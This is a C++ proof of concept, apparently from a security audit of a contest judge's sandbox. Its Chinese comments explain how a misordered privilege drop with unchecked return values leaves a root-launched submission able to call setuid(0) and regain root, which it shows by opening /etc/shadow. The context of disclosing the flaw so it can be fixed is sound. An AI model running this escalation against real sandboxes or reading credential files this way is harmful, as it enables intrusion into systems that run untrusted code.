// 漏洞编号: V-01  (root 场景下降权链残留 suid=0 -> 选手可恢复 root)
// 原理: 降权顺序为 seteuid(60000) -> setuid(60000) -> setgid(2000) -> setegid(2000),
//       且不检查返回值。以 root 启动时:
//         seteuid(60000) 成功, euid 变为 60000 且 capabilities 被清空;
//         随后 setuid(60000) 因无 CAP_SETUID 且 60000 != ruid/suid(0) 而 EPERM;
//         setgid/setegid(2000) 同样 EPERM。
//       最终进程 ruid=0, suid=0, euid=60000 -> 选手调用 setuid(0) 即可恢复 root。
// 验证: 以 root 启动评测器时本程序会打印 "restored root euid=0"。
#include <unistd.h>
#include <cstdio>
#include <cstring>
#include <cerrno>

int main() {
    std::fprintf(stderr, "[poc] before: uid=%d euid=%d gid=%d egid=%d\n",
                 getuid(), geteuid(), getgid(), getegid());

    // ruid 或 suid 为 0 时, 非特权进程也可把 euid 设回 0
    if (getuid() == 0 || geteuid() == 0) {
        if (setuid(0) == 0) {
            std::fprintf(stderr, "[poc] RESTORED root: euid=%d\n", geteuid());
            // 证明能力: 打开仅 root 可读的文件
            FILE *f = std::fopen("/etc/shadow", "r");
            std::fprintf(stderr, "[poc] open(/etc/shadow) => %s\n", f ? "OK" : strerror(errno));
            if (f) std::fclose(f);
        } else {
            std::perror("[poc] setuid(0)");
        }
    } else {
        std::fprintf(stderr, "[poc] not root context, nothing to restore\n");
    }
    return 0;
}
